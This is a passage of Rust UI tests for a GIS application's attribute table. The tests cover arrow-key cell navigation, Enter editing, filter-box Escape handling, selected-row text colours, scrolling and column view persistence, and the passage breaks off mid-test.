    /// A click makes a cell current, and each arrow moves it as the table shows its rows and
    /// columns: sorted, filtered, reordered and with a column hidden. It stops at the edges, leaves
    /// the selection alone, and goes with its feature, its field or its table.
    #[test]
    fn arrow_keys_move_the_current_cell_as_the_table_shows_it() {
        use egui::Key::{ArrowDown, ArrowLeft, ArrowRight, ArrowUp};
        let (app, id) = places();
        let mut h = window(app);
        assert_eq!(current(&h), None);
        h.get_by_label("Bravo").click();
        h.run_steps(3);
        assert_eq!(current(&h), at("Bravo", "Name"));
        let selected = |h: &Window| h.state().session.map().layer(id).unwrap().selection.clone();
        assert_eq!(selected(&h), [1], "the click selects, as before");

        for (pressed, want) in [
            (ArrowDown, ("Charlie", "Name")),
            (ArrowRight, ("Charlie", "Note")),
            (ArrowRight, ("Charlie", "Rank")),
            (ArrowRight, ("Charlie", "Rank")),
            (ArrowDown, ("Delta", "Rank")),
            (ArrowDown, ("Delta", "Rank")),
            (ArrowLeft, ("Delta", "Note")),
            (ArrowLeft, ("Delta", "Name")),
            (ArrowLeft, ("Delta", "Feature ID")),
            (ArrowLeft, ("Delta", "Feature ID")),
            (ArrowUp, ("Charlie", "Feature ID")),
            (ArrowUp, ("Bravo", "Feature ID")),
            (ArrowUp, ("Alpha", "Feature ID")),
            (ArrowUp, ("Alpha", "Feature ID")),
        ] {
            key(&mut h, pressed);
            assert_eq!(current(&h), at(want.0, want.1), "after {pressed:?}");
            assert_eq!(selected(&h), [1], "the selection stays");
        }
        // A widget that has the keyboard (reached with Tab) keeps the keys: the cell stays. A
        // click on a cell takes the keyboard back for the table.
        key(&mut h, egui::Key::Tab);
        assert!(h.ctx.memory(|m| m.focused()).is_some(), "Tab gave a widget the keyboard");
        key(&mut h, ArrowDown);
        assert_eq!(current(&h), at("Alpha", "Feature ID"), "the arrows are the focused widget's");
        h.get_by_label("Bravo").click();
        h.run_steps(3);
        assert_eq!(current(&h), at("Bravo", "Name"));
        key(&mut h, ArrowUp);
        key(&mut h, ArrowLeft);
        assert_eq!(current(&h), at("Alpha", "Feature ID"), "the arrows are the table's again");
        assert_eq!(selected(&h), [1]);
        // Two presses in one frame move twice.
        h.input_mut().events.extend([ArrowDown, ArrowDown].map(|key| egui::Event::Key {
            key,
            physical_key: None,
            pressed: true,
            repeat: false,
            modifiers: egui::Modifiers::NONE,
        }));
        h.run_steps(3);
        assert_eq!(current(&h), at("Charlie", "Feature ID"));
        // A held key repeats.
        for (held, want) in [(ArrowUp, "Alpha"), (ArrowDown, "Charlie")] {
            h.key_down(held);
            h.key_down(held);
            h.key_up(held);
            h.run_steps(3);
            assert_eq!(current(&h), at(want, "Feature ID"), "held {held:?}");
        }
        // Held from the map, then the wheel turned over the table: the table doesn't take the
        // map's held arrow.
        let row = h.get_by_label("Charlie").rect().center();
        let arrow =
            |pressed, repeat| egui::Event::Key { key: ArrowUp, physical_key: None, pressed, repeat, modifiers: egui::Modifiers::NONE };
        h.input_mut().events.extend([egui::Event::PointerMoved(ON_THE_VIEW), crate::inuse::wheel_for_tests(), arrow(true, false)]);
        h.run_steps(2);
        h.input_mut().events.extend([egui::Event::PointerMoved(row), crate::inuse::wheel_for_tests(), arrow(true, true)]);
        h.run_steps(2);
        assert_eq!(crate::inuse::pane(h.state()), crate::inuse::Pane::Table);
        assert_eq!(current(&h), at("Charlie", "Feature ID"), "the map's held arrow moves no cell");
        h.input_mut().events.push(arrow(false, false));
        h.run_steps(2);

        // Sorted by rank (Bravo, Delta, Alpha, Charlie), Rank moved to the front and Note hidden.
        let fields = h.state().session.map().layer(id).unwrap().dataset.fields.clone();
        let instance = h.state().session.map().layer(id).unwrap().instance_id();
        let mut view = TableView::default();
        view.shift(&fields, 2, true);
        view.shift(&fields, 2, true);
        view.hide(&fields, 1);
        h.state_mut().table.views.insert(ViewKey::Layer(instance), view);
        h.run_steps(2);
        h.get_by_label("Rank").click();
        h.run_steps(3);
        assert_eq!(current(&h), at("Charlie", "Feature ID"), "the cell stays with its feature");
        for (pressed, want) in [
            (ArrowUp, ("Alpha", "Feature ID")),
            (ArrowRight, ("Alpha", "Rank")),
            (ArrowRight, ("Alpha", "Name")),
            (ArrowRight, ("Alpha", "Name")),
            (ArrowUp, ("Delta", "Name")),
            (ArrowUp, ("Bravo", "Name")),
            (ArrowUp, ("Bravo", "Name")),
        ] {
            key(&mut h, pressed);
            assert_eq!(current(&h), at(want.0, want.1), "sorted, after {pressed:?}");
        }
        // Filtered to the names with an "l" (Delta, Alpha, Charlie): Bravo is left out, so an arrow
        // starts at the first row shown, in the same column.
        h.state_mut().table.seed_filter_for_tests("l");
        h.run_steps(2);
        for (pressed, want) in [(ArrowDown, "Delta"), (ArrowDown, "Alpha"), (ArrowDown, "Charlie"), (ArrowDown, "Charlie")] {
            key(&mut h, pressed);
            assert_eq!(current(&h), at(want, "Name"), "filtered, after {pressed:?}");
        }
        // A hidden column's cell starts again at the first column, in the same row.
        let mut view = TableView::default();
        view.hide(&fields, 0);
        h.state_mut().table.views.insert(ViewKey::Layer(instance), view);
        h.state_mut().table.seed_filter_for_tests("");
        h.state_mut().table.sort.clear();
        h.run_steps(2);
        key(&mut h, ArrowUp);
        assert_eq!(current(&h), at("Charlie", "Feature ID"));
        assert_eq!(selected(&h), [1]);

        // Edits under it: another field added and a row before it deleted leave it; its own field
        // or feature gone, it goes. Then the first arrow starts at the first row and column.
        key(&mut h, ArrowRight);
        assert_eq!(current(&h), at("Charlie", "Note"));
        h.state_mut().run("edit.addField", json!({"layer": id, "name": "Extra", "type": "long"})).unwrap();
        h.state_mut().run("edit.delete", Value::Null).unwrap();
        h.run_steps(2);
        assert_eq!(current(&h), at("Charlie", "Note"), "Bravo, above it, was deleted");
        h.state_mut().run("edit.deleteField", json!({"layer": id, "field": "Note"})).unwrap();
        h.run_steps(2);
        assert!(h.state().table.current.is_none(), "its field is gone");
        key(&mut h, ArrowDown);
        assert_eq!(current(&h), at("Alpha", "Feature ID"));
        h.state_mut().run("select.rows", json!({"layer": id, "rows": [0], "mode": "new"})).unwrap();
        h.state_mut().run("edit.delete", Value::Null).unwrap();
        h.run_steps(2);
        assert!(h.state().table.current.is_none(), "its feature is gone");

        // Another table, and another project, start with none.
        let table = h.state_mut().run("layer.addDataText", json!({"fileName": "sites.csv", "text": "Name\nEcho\nFoxtrot\n"})).unwrap();
        key(&mut h, ArrowDown);
        assert!(h.state().table.current.is_some());
        h.state_mut().session.table_layer = None;
        h.state_mut().session.table_standalone = table["id"].as_u64().and_then(|id| u32::try_from(id).ok());
        h.run_steps(2);
        assert!(h.state().table.current.is_none(), "another table");
        h.get_by_label("Echo").click();
        h.run_steps(3);
        key(&mut h, ArrowDown);
        assert_eq!(current(&h), at("Foxtrot", "Name"), "a standalone table's cells too");
        h.state_mut().run("project.new", Value::Null).unwrap();
        h.run_steps(2);
        assert!(h.state().table.current.is_none(), "another project");
    }

    /// The arrows are the table's only while it is the pane in use and nothing is being typed: with
    /// the map in use they pan it; a text box keeps them; and a selected layout element is nudged
    /// only while the layout is in use.
    #[test]
    fn the_cell_keys_are_the_tables_only_while_it_is_in_use() {
        use crate::inuse::{Pane, pane};
        use egui::Key::{ArrowDown, ArrowRight, Enter};
        let (app, id) = places();
        let mut h = window(app);
        let center = |h: &Window| {
            let at = h.state().session.map().camera.center_lonlat();
            (at.x, at.y)
        };
        h.get_by_label("Alpha").click();
        h.run_steps(3);
        assert_eq!(pane(h.state()), Pane::Table);
        let before = center(&h);
        key(&mut h, ArrowDown);
        assert_eq!(current(&h), at("Bravo", "Name"));
        assert_eq!(center(&h), before, "the map doesn't pan too");

        wheel(&mut h, ON_THE_VIEW, 1.0);
        assert_eq!(pane(h.state()), Pane::View);
        let before = center(&h);
        key(&mut h, ArrowDown);
        key(&mut h, Enter);
        assert_eq!(current(&h), at("Bravo", "Name"), "the map is in use");
        assert!(h.state().table.editing.is_none());
        assert_ne!(center(&h), before, "the arrow pans the map");

        // In the filter box the arrows move its cursor, and Enter leaves the cell alone.
        h.get_by_label("Alpha").click();
        h.run_steps(3);
        let row = h.get_by_label("Selected only").rect().center().y;
        let inputs = h.query_all_by_role(egui::accesskit::Role::TextInput);
        let filter: Vec<_> = inputs.filter(|n| (n.rect().center().y - row).abs() < 12.0).collect();
        assert_eq!(filter.len(), 1, "the filter box is the text box in the table's toolbar");
        filter[0].click();
        h.run_steps(3);
        assert!(h.ctx.egui_wants_keyboard_input(), "the cursor is in the filter box");
        assert_eq!(pane(h.state()), Pane::Table);
        key(&mut h, ArrowDown);
        key(&mut h, ArrowRight);
        assert_eq!(current(&h), at("Alpha", "Name"));
        key(&mut h, Enter);
        assert!(h.state().table.editing.is_none());

        // A key the user bound to a command still runs it.
        let bound = crate::keymap::Chord::parse("ArrowRight").unwrap();
        h.state_mut().ui.keymap.assign(bound, "select.clear", Value::Null);
        h.get_by_label("Alpha").click();
        h.run_steps(3);
        key(&mut h, ArrowRight);
        assert!(h.state().session.map().layer(id).unwrap().selection.is_empty(), "the shortcut ran");
        assert_eq!(current(&h), at("Alpha", "Name"), "and the cell stayed");
        h.state_mut().ui.keymap.remove(bound);

        // A layout's element selected: the arrows are the cells' while the table is in use.
        h.state_mut().run("layout.new", json!({"name": "Sheet"})).unwrap();
        let li = h.state().session.active_layout.unwrap();
        let title = h.state().session.project.layouts[li].elements.iter().find(|e| e.name == "Title").unwrap().id;
        h.run_steps(3);
        h.get_by_label("Alpha").click();
        h.run_steps(3);
        h.state_mut().layout.selected = Some(title);
        h.run_steps(2);
        let place = |h: &Window| {
            let e = h.state().session.project.layouts[li].element(title).unwrap();
            (e.x, e.y)
        };
        let before = place(&h);
        key(&mut h, ArrowDown);
        h.key_press_modifiers(egui::Modifiers::SHIFT, ArrowDown);
        h.run_steps(2);
        assert_eq!(current(&h), at("Bravo", "Name"));
        assert_eq!(place(&h), before, "no nudge, with Shift or without");
        wheel(&mut h, ON_THE_VIEW, 1.0);
        assert_eq!(pane(h.state()), Pane::View);
        key(&mut h, ArrowDown);
        assert_ne!(place(&h), before, "the layout is in use");
        assert_eq!(current(&h), at("Bravo", "Name"));
    }

    /// The Filter rows box is the Layers pane's filter box (#5411): Escape clears the text and
    /// keeps the cursor, an empty box lets the cursor go, neither moves the map's tool, and the ✕
    /// clears the text too.
    #[test]
    fn escape_in_the_filter_rows_box_clears_it_without_changing_the_tool() {
        use egui::Key::Escape;
        use rustgis_engine::Tool;
        let (mut app, _) = places();
        app.session.tool = Tool::Select;
        let mut h = window(app);
        h.set_size(vec2(1400.0, 900.0));
        h.run_steps(2);
        h.get_by_label("Alpha").click();
        h.run_steps(3);
        let row = h.get_by_label("Selected only").rect().center().y;
        let inputs = h.query_all_by_role(egui::accesskit::Role::TextInput);
        let filter: Vec<_> = inputs.filter(|n| (n.rect().center().y - row).abs() < 12.0).collect();
        assert_eq!(filter.len(), 1, "the filter box is the text box in the toolbar");
        filter[0].click();
        h.run_steps(2);
        h.query_all_by_role(egui::accesskit::Role::TextInput).find(|n| n.is_focused()).unwrap().type_text("alp");
        h.run_steps(2);
        assert_eq!(h.state().table.filter_for_tests(), "alp");
        key(&mut h, Escape);
        h.run_steps(2);
        assert_eq!(h.state().table.filter_for_tests(), "", "Escape cleared the text");
        assert_eq!(h.state().session.tool, Tool::Select, "and left the map's tool alone");
        assert!(h.ctx.egui_wants_keyboard_input(), "the cursor stays in the box");
        key(&mut h, Escape);
        h.run_steps(2);
        assert_eq!(h.state().table.filter_for_tests(), "");
        assert_eq!(h.state().session.tool, Tool::Select, "the empty box lets the cursor go without moving the tool");
        assert!(!h.ctx.egui_wants_keyboard_input(), "the cursor left the box");
        key(&mut h, Escape);
        h.run_steps(2);
        assert_eq!(h.state().session.tool, Tool::Explore, "out of the box, Escape is the map's again");
        h.state_mut().session.tool = Tool::Select;

        // The ✕ clears it while there is text.
        let inputs = h.query_all_by_role(egui::accesskit::Role::TextInput);
        let filter: Vec<_> = inputs.filter(|n| (n.rect().center().y - row).abs() < 12.0).collect();
        filter[0].click();
        h.run_steps(2);
        h.query_all_by_role(egui::accesskit::Role::TextInput).find(|n| n.is_focused()).unwrap().type_text("bravo");
        h.run_steps(2);
        assert_eq!(h.state().table.filter_for_tests(), "bravo");
        let clear: Vec<_> = h.query_all_by_label("Clear").filter(|n| (n.rect().center().y - row).abs() < 12.0).collect();
        assert_eq!(clear.len(), 1, "the box has its own ✕");
        clear[0].click();
        h.run_steps(2);
        assert_eq!(h.state().table.filter_for_tests(), "", "the ✕ cleared the text");
        assert_eq!(h.state().session.tool, Tool::Select);
    }

    /// A standalone table gets the same Filter rows box as a layer's table.
    #[test]
    fn escape_in_a_standalone_tables_filter_rows_box_clears_it() {
        use egui::Key::Escape;
        use rustgis_engine::Tool;
        let (mut app, _) = places();
        let table = app.run("layer.addDataText", json!({"fileName": "sites.csv", "text": "Name\nAlpha\nBravo\n"})).unwrap();
        app.session.table_layer = None;
        app.session.table_standalone = table["id"].as_u64().and_then(|id| u32::try_from(id).ok());
        app.session.tool = Tool::Select;
        let mut h = window(app);
        h.run_steps(2);
        let row = h.get_by_label("Selected only").rect().center().y;
        let inputs = h.query_all_by_role(egui::accesskit::Role::TextInput);
        let filter: Vec<_> = inputs.filter(|n| (n.rect().center().y - row).abs() < 12.0).collect();
        assert_eq!(filter.len(), 1, "the standalone table has the filter box");
        filter[0].click();
        h.run_steps(2);
        h.query_all_by_role(egui::accesskit::Role::TextInput).find(|n| n.is_focused()).unwrap().type_text("alp");
        h.run_steps(2);
        assert_eq!(h.state().table.filter_for_tests(), "alp");
        key(&mut h, Escape);
        h.run_steps(2);
        assert_eq!(h.state().table.filter_for_tests(), "", "Escape cleared the standalone table's filter");
        assert_eq!(h.state().session.tool, Tool::Select);
        assert!(h.ctx.egui_wants_keyboard_input(), "and kept the cursor in the box");
    }

    /// Enter edits the current cell as a double-click does: the value typed is kept, Escape leaves
    /// it, a held Enter doesn't reopen it, and Feature ID or a dialog up leave Enter alone.
    #[test]
    fn enter_edits_the_current_cell() {
        use egui::Key::{ArrowDown, ArrowLeft, Enter, Escape};
        let (app, id) = places();
        let mut h = window(app);
        let name = |h: &Window, row: usize| h.state().session.map().layer(id).unwrap().dataset.value(row, 0).to_string();
        h.get_by_label("Alpha").click();
        h.run_steps(3);
        let selected = h.state().session.map().layer(id).unwrap().selection.clone();
        key(&mut h, ArrowDown);
        key(&mut h, Enter);
        let fid = h.state().session.map().layer(id).unwrap().dataset.features.row(1).unwrap().id();
        assert_eq!(h.state().table.editing.as_ref().map(|e| (e.fid, e.col)), Some((fid, 0)), "the current cell, not the selected");
        h.event(egui::Event::Text(" two".into()));
        h.run_steps(2);
        // The arrows are the editor's.
        key(&mut h, ArrowDown);
        assert_eq!(current(&h), at("Bravo", "Name"));
        // Enter held: it keeps the value, and its repeat doesn't open the cell again.
        h.key_down(Enter);
        h.run_steps(2);
        h.key_down(Enter);
        h.run_steps(2);
        h.key_up(Enter);
        h.run_steps(2);
        assert_eq!(name(&h, 1), "Bravo two");
        assert!(h.state().table.editing.is_none(), "the editor closed");
        assert_eq!(current(&h), at("Bravo two", "Name"), "still the current cell");
        assert_eq!(h.state().session.map().layer(id).unwrap().selection, selected);

        key(&mut h, Enter);
        h.event(egui::Event::Text(" no".into()));
        h.run_steps(2);
        key(&mut h, Escape);
        assert!(h.state().table.editing.is_none());
        assert_eq!(name(&h, 1), "Bravo two", "Escape leaves it");
        key(&mut h, ArrowDown);
        assert_eq!(current(&h), at("Charlie", "Name"), "the arrows are the table's again");

        // With editing turned off it opens, and keeping the value says why it can't.
        h.state_mut().run("edit.enable", json!({"on": false})).unwrap();
        let mark = h.state().session.notice_mark();
        key(&mut h, Enter);
        h.event(egui::Event::Text("x".into()));
        h.run_steps(2);
        key(&mut h, Enter);
        assert_eq!(name(&h, 2), "Charlie");
        assert!(h.state().session.notices_since(mark).iter().any(|n| n.text.contains("editing is turned off")));
        h.state_mut().run("edit.enable", json!({"on": true})).unwrap();

        // A dialog that is up has Enter.
        h.state_mut().run("ui.dialog", json!({"name": "bookmark"})).unwrap();
        h.run_steps(3);
        key(&mut h, Enter);
        assert!(h.state().table.editing.is_none(), "Enter was the dialog's");
        h.state_mut().dialogs.open = None;
        h.run_steps(2);

        // Feature ID can't be edited.
        h.get_by_label("Alpha").click();
        h.run_steps(3);
        key(&mut h, ArrowLeft);
        assert_eq!(current(&h), at("Alpha", "Feature ID"));
        key(&mut h, Enter);
        assert!(h.state().table.editing.is_none());
    }

    /// The texts of the table's row that shows `value`, left to right, each with the colour it is
    /// drawn in; of a cell being edited, its text box's.
    fn row_inks(h: &Window, value: &str) -> Vec<(String, egui::Color32)> {
        fn walk(shape: &egui::Shape, within: egui::Rect, out: &mut Vec<(f32, String, egui::Color32)>) {
            match shape {
                egui::Shape::Vec(all) => all.iter().for_each(|s| walk(s, within, out)),
                egui::Shape::Text(t) if within.contains(t.visual_bounding_rect().center()) => {
                    let Some(section) = t.galley.job.sections.first() else { return };
                    let own = t.override_text_color.unwrap_or(section.format.color);
                    let ink = if own == egui::Color32::PLACEHOLDER { t.fallback_color } else { own };
                    out.push((t.pos.x, t.galley.text().to_string(), ink));
                }
                _ => {}
            }
        }
        let left = h.get_by_label("Feature ID").rect().left() - 8.0;
        let row = h.get_by_label(value).rect();
        let within = egui::Rect::from_x_y_ranges(left..=1200.0, row.top()..=row.bottom());
        let mut found = Vec::new();
        h.output().shapes.iter().for_each(|s| walk(&s.shape, within, &mut found));
        found.sort_by(|a, b| a.0.total_cmp(&b.0));
        found.into_iter().map(|(_, text, ink)| (text, ink)).collect()
    }

    /// #5409: egui draws a selected row's text in the accent, hard to read on the selection's bar.
    #[test]
    fn a_selected_rows_text_is_in_the_normal_colour() {
        for dark in [false, true] {
            let (mut app, id) = places();
            app.run("ui.theme", json!({"dark": dark})).unwrap();
            for row in [0, 1] {
                app.session.run("edit.setValue", &json!({"layer": id, "row": row, "field": "Rank", "value": null})).unwrap();
            }
            let fid = |row: usize| app.session.map().layer(id).unwrap().dataset.features.row(row).unwrap().id().to_string();
            let (first, second) = (fid(0), fid(1));
            let mut h = window(app);
            let t = Tokens::get(&h.ctx);
            assert_eq!(t.dark, dark);
            // The click selects the row and makes its Name the current cell.
            h.get_by_label("Alpha").click();
            h.run_steps(3);
            assert_eq!(h.state().session.map().layer(id).unwrap().selection, [0]);
            let row = |fid: &str, name: &str, id_ink| {
                [(fid, id_ink), (name, t.text), (&format!("note {name}"), t.text), ("<Null>", t.text_disabled)]
                    .map(|(text, ink)| (text.to_string(), ink))
            };
            assert_eq!(row_inks(&h, "note Alpha"), row(&first, "Alpha", t.text), "selected, dark: {dark}");
            assert_eq!(row_inks(&h, "note Bravo"), row(&second, "Bravo", t.text_dim), "not selected, dark: {dark}");
            // Its Name opened for editing: the text box's text too.
            key(&mut h, egui::Key::Enter);
            assert!(h.state().table.editing.is_some());
            assert_eq!(row_inks(&h, "note Alpha"), row(&first, "Alpha", t.text), "being edited, dark: {dark}");
        }
    }

    /// The table scrolls, down and sideways, to keep the current cell in view, and Enter scrolls
    /// back to a cell scrolled away from before it edits it.
    #[test]
    fn the_table_scrolls_to_the_current_cell() {
        use egui::Key::{ArrowDown, ArrowLeft, ArrowRight, ArrowUp, Enter};
        let names: Vec<String> = (0..14).map(|c| format!("field{c}")).collect();
        let mut ds =
            Dataset::new("Grid", rustgis_engine::data::GeometryType::Point, fields(&names.iter().map(String::as_str).collect::<Vec<_>>()));
        for r in 0..200 {
            ds.push(None, (0..14).map(|c| V::Text(format!("r{r}c{c}"))).collect());
        }
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let id = app.session.map_mut().add_dataset(ds);
        app.session.table_layer = Some(id);
        app.run("edit.enable", json!({"on": true})).unwrap();
        let mut h = window(app);
        h.get_by_label("r0c0").click();
        h.run_steps(3);
        // Where the table's columns start, right of the Layers pane.
        let left = h.get_by_label("Feature ID").rect().left() - 8.0;
        // Drawn inside the table: right of its edge, below the column headers and above the
        // status bar.
        let in_view = |h: &Window, cell: &str| {
            let header = h.get_by_label("Feature ID").rect().bottom();
            let Some(r) = h.query_by_label(cell).map(|n| n.rect()) else { return false };
            r.left() >= left && r.right() <= 1200.0 && r.top() >= header && r.bottom() <= 875.0
        };
        // A key, and the frames in which the scroll it asks for is drawn.
        let step = |h: &mut Window, pressed: egui::Key| {
            key(h, pressed);
            h.run_steps(2);
        };
        assert!(in_view(&h, "r0c0") && !in_view(&h, "r40c0") && !in_view(&h, "r0c13"));
        for row in 1..=40 {
            step(&mut h, ArrowDown);
            assert!(in_view(&h, &format!("r{row}c0")), "row {row} is in view");
        }
        for column in 1..14 {
            step(&mut h, ArrowRight);
            assert!(in_view(&h, &format!("r40c{column}")), "column {column} is in view");
        }
        for column in (0..13).rev() {
            step(&mut h, ArrowLeft);
            assert!(in_view(&h, &format!("r40c{column}")), "column {column} is back in view");
        }
        step(&mut h, ArrowLeft);
        let id_header = h.get_by_label("Feature ID").rect();
        assert!(id_header.left() >= left, "the Feature ID column is in view: {id_header:?}");
        step(&mut h, ArrowRight);
        for row in (0..40).rev() {
            step(&mut h, ArrowUp);
            assert!(in_view(&h, &format!("r{row}c0")), "row {row} is back in view");
        }

        // Scrolled far from the cell, Enter scrolls back and the editor takes what is typed.
        let on_table = h.get_by_label("r2c3").rect().center();
        wheel(&mut h, on_table, -60.0);
        assert!(h.query_by_label("r0c0").is_none(), "scrolled away");
        key(&mut h, Enter);
        h.run_steps(4);
        h.event(egui::Event::Text("!".into()));
        h.run_steps(2);
        key(&mut h, Enter);
        let value = h.state().session.map().layer(id).unwrap().dataset.value(0, 0).to_string();
        assert_eq!(value, "r0c0!");
        assert!(in_view(&h, "r0c0!"), "and the table shows it");
    }

    fn fields(names: &[&str]) -> Vec<Field> {
        names.iter().map(|n| Field::new(*n, rustgis_engine::data::FieldType::Text)).collect()
    }

    fn names(fields: &[Field], idx: &[usize]) -> Vec<String> {
        idx.iter().filter_map(|&i| fields.get(i)).map(|f| f.name.clone()).collect()
    }

    #[test]
    fn columns_hide_reorder_and_show_all() {
        let fs = fields(&["a", "b", "c", "d"]);
        let mut v = TableView::default();
        assert_eq!(v.shown(&fs), vec![0, 1, 2, 3]);
        // The ends can't move outward.
        assert_eq!(v.neighbour(&fs, 0, true), None);
        assert_eq!(v.neighbour(&fs, 3, false), None);
        v.shift(&fs, 2, true);
        assert_eq!(names(&fs, &v.shown(&fs)), ["a", "c", "b", "d"]);
        v.shift(&fs, 0, false);
        assert_eq!(names(&fs, &v.shown(&fs)), ["c", "a", "b", "d"]);
        // A hidden column is skipped, and keeps its place among the others.
        v.hide(&fs, 0);
        v.hide(&fs, 0);
        assert_eq!(v.hidden_count(&fs), 1);
        assert_eq!(names(&fs, &v.shown(&fs)), ["c", "b", "d"]);
        v.shift(&fs, 1, true);
        assert_eq!(names(&fs, &v.shown(&fs)), ["b", "c", "d"]);
        v.shift(&fs, 1, false);
        v.show_all();
        assert_eq!(v.hidden_count(&fs), 0);
        assert_eq!(names(&fs, &v.layout(&fs)), ["c", "a", "b", "d"]);
    }

    #[test]
    fn columns_survive_added_and_deleted_fields() {
        let mut fs = fields(&["a", "b", "c"]);
        let mut v = TableView::default();
        v.hide(&fs, 1);
        v.shift(&fs, 2, true);
        v.shift(&fs, 0, false);
        assert_eq!(names(&fs, &v.shown(&fs)), ["c", "a"]);
        // A field deleted before the hidden one: "b" stays hidden, the rest keep their order.
        fs.remove(0);
        v.repair(&fs);
        assert_eq!(names(&fs, &v.shown(&fs)), ["c"]);
        assert_eq!(v.hidden_count(&fs), 1);
        // A new field shows, at the end.
        fs.push(Field::new("e", rustgis_engine::data::FieldType::Text));
        v.repair(&fs);
        assert_eq!(names(&fs, &v.shown(&fs)), ["c", "e"]);
        // A deleted then re-added field starts visible, not hidden again.
        fs.remove(0);
        v.repair(&fs);
        fs.insert(0, Field::new("b", rustgis_engine::data::FieldType::Text));
        v.repair(&fs);
        assert_eq!(v.hidden_count(&fs), 0);
        assert_eq!(names(&fs, &v.shown(&fs)), ["c", "b", "e"]);
    }

    /// Two fields of one name, as a file can have, are hidden apart.
    #[test]
    fn columns_of_one_name_hide_apart() {
        let fs = fields(&["a", "a", "b"]);
        let mut v = TableView::default();
        v.hide(&fs, 1);
        assert_eq!(v.shown(&fs), vec![0, 2]);
        assert_eq!(v.hidden_count(&fs), 1);
        // With the second gone, the one left is shown.
        let fs = fields(&["a", "b"]);
        v.repair(&fs);
        assert_eq!(v.shown(&fs), vec![0, 1]);
    }

    /// Two fields of one name move apart, and a third added later follows them, not before.
    #[test]
    fn columns_of_one_name_move_apart() {
        let mut fs = fields(&["a", "a", "b"]);
        let mut v = TableView::default();
        v.shift(&fs, 1, true);
        assert_eq!(v.shown(&fs), vec![1, 0, 2]);
        v.shift(&fs, 1, false);
        v.shift(&fs, 2, true);
        assert_eq!(v.shown(&fs), vec![0, 2, 1]);
        fs.push(Field::new("a", rustgis_engine::data::FieldType::Text));
        v.repair(&fs);
        assert_eq!(v.shown(&fs), vec![0, 2, 1, 3]);
        // The last one gone, the others keep their places.
        fs.pop();
        fs.remove(1);
        v.repair(&fs);
        assert_eq!(names(&fs, &v.shown(&fs)), ["a", "b"]);
    }

    /// A column view follows commands run while the table is closed, and belongs to its project:
    /// a field deleted and added again starts visible, a removed layer's view is forgotten, and
    /// another project starts with every column shown.
    #[test]
    fn column_views_follow_commands_and_projects() {
        let mut app = RustGisApp::with_sample();
        // The table follows this project from here.
        prune_views(&mut app);
        assert_eq!(app.session.table_layer, None, "the table is closed");
        let hidden = |app: &RustGisApp, name: &str| {
            let l = app.session.map().layers.iter().find(|l| l.name == name).unwrap();
            let fields = &l.dataset.fields;
            app.table.views.get(&ViewKey::Layer(l.instance_id())).map(|v| v.hidden_count(fields))
        };
        let hide = |app: &mut RustGisApp, name: &str, field: &str| {
            let l = app.session.map().layers.iter().find(|l| l.name == name).unwrap();
            let i = l.dataset.field_index(field).unwrap();
            let mut v = TableView::default();
            v.hide(&l.dataset.fields, i);
            app.table.views.insert(ViewKey::Layer(l.instance_id()), v);
        };
        hide(&mut app, "Countries", "pop_est");
        assert_eq!(hidden(&app, "Countries"), Some(1));
        app.run("edit.deleteField", json!({"layer": "Countries", "field": "pop_est"})).unwrap();
        app.run("edit.addField", json!({"layer": "Countries", "name": "pop_est", "type": "long"})).unwrap();
        assert_eq!(hidden(&app, "Countries"), Some(0), "added again, shown");
        // A removed layer's view goes with it.
        hide(&mut app, "Cities", "name");
        app.run("layer.remove", json!({"layer": "Cities"})).unwrap();
        assert_eq!(app.table.views.len(), 1, "only Countries' view is left");
        // Another project: its layers reuse the ids and names, but none of the views.
        hide(&mut app, "Countries", "pop_est");
        app.run("project.sample", json!({})).unwrap();
        assert!(app.table.views.is_empty());
        assert_eq!(hidden(&app, "Countries"), None);
    }

    /// A project opened past the app (an agent's or a script's command, run on the session) still
    /// leaves the old one's views behind: a standalone table there, under the same id and with the
    /// same fields, shows every column.
    #[test]
    fn column_views_are_forgotten_when_an_agent_opens_a_project() {
        let table = |app: &mut RustGisApp| {
            let fields = fields(&["a", "b"]);
            let id = app.session.project.add_table(Dataset::new("Notes", rustgis_engine::data::GeometryType::Point, fields.clone()));
            (id, fields)
        };
        let mut app = RustGisApp::with_sample();
        // The table follows this project from here.
        prune_views(&mut app);
        let (id, fs) = table(&mut app);
        let table_instance = Some(app.session.project.table(id).unwrap().instance_id());
        let mut v = TableView::default();
        v.hide(&fs, 0);
        app.table.views.insert(ViewKey::Table(id), v);
        prune_views(&mut app);
        assert_eq!(app.table.views.get(&ViewKey::Table(id)).map(|v| v.hidden_count(&fs)), Some(1), "kept in its project");
        app.table.editing = Some(CellEdit::new(ViewKey::Table(id), 1, 0, "old draft".into(), &fs, table_instance));
        app.session.run("project.new", &json!({})).unwrap();
        let (again, _) = table(&mut app);
        assert_eq!(again, id, "the new project's table takes the same id");
        prune_views(&mut app);
        assert!(app.table.views.is_empty());
        assert!(app.table.editing.is_none(), "a pending draft must not reach the new project's same-id table");
    }

    /// A cell reopened before its last value landed shows that older one. Retyped after the save,
    /// it is written; left untouched, the saved value stays (#5681).
    #[test]
    fn a_retyped_value_is_written_over_one_saved_meanwhile() {
        // Typed, set by assistive technology, or left untouched.
        for by in ["keys", "assistive", "none"] {
            let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
            let added = app.run("layer.addDataText", json!({"fileName": "stale.csv", "text": "name,n\nold,1\n"})).unwrap();
            app.run("edit.enable", json!({"on": true})).unwrap();
            let id = added["id"].as_u64().unwrap() as u32;
            app.session.table_standalone = Some(id);
            let fields = app.session.project.tables[0].dataset.fields.clone();
            let fid = app.session.project.tables[0].dataset.features[0].id;
            let table_instance = Some(app.session.project.tables[0].instance_id());
            let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
                |ui, app: &mut RustGisApp| {
                    let ctx = ui.ctx().clone();
                    app.logic(&ctx);
                    app.ui(ui);
                },
                app,
            );
            h.run_steps(4);
            h.state_mut().table.editing = Some(CellEdit::new(ViewKey::Table(id), fid, 0, "old".into(), &fields, table_instance));
            h.run_steps(2);
            // The earlier edit of the cell lands while its box is open.
            h.state_mut().session.run("edit.setValue", &json!({"table": id, "row": 0, "field": "name", "value": "saved"})).unwrap();
            h.run_steps(2);
            if by == "keys" {
                h.key_press_modifiers(egui::Modifiers::COMMAND, egui::Key::A);
                h.run_steps(2);
                h.event(egui::Event::Text("old".into()));
                h.run_steps(2);
            }
            if by == "assistive" {
                h.event(egui::Event::AccessKitActionRequest(egui::accesskit::ActionRequest {
                    action: egui::accesskit::Action::SetValue,
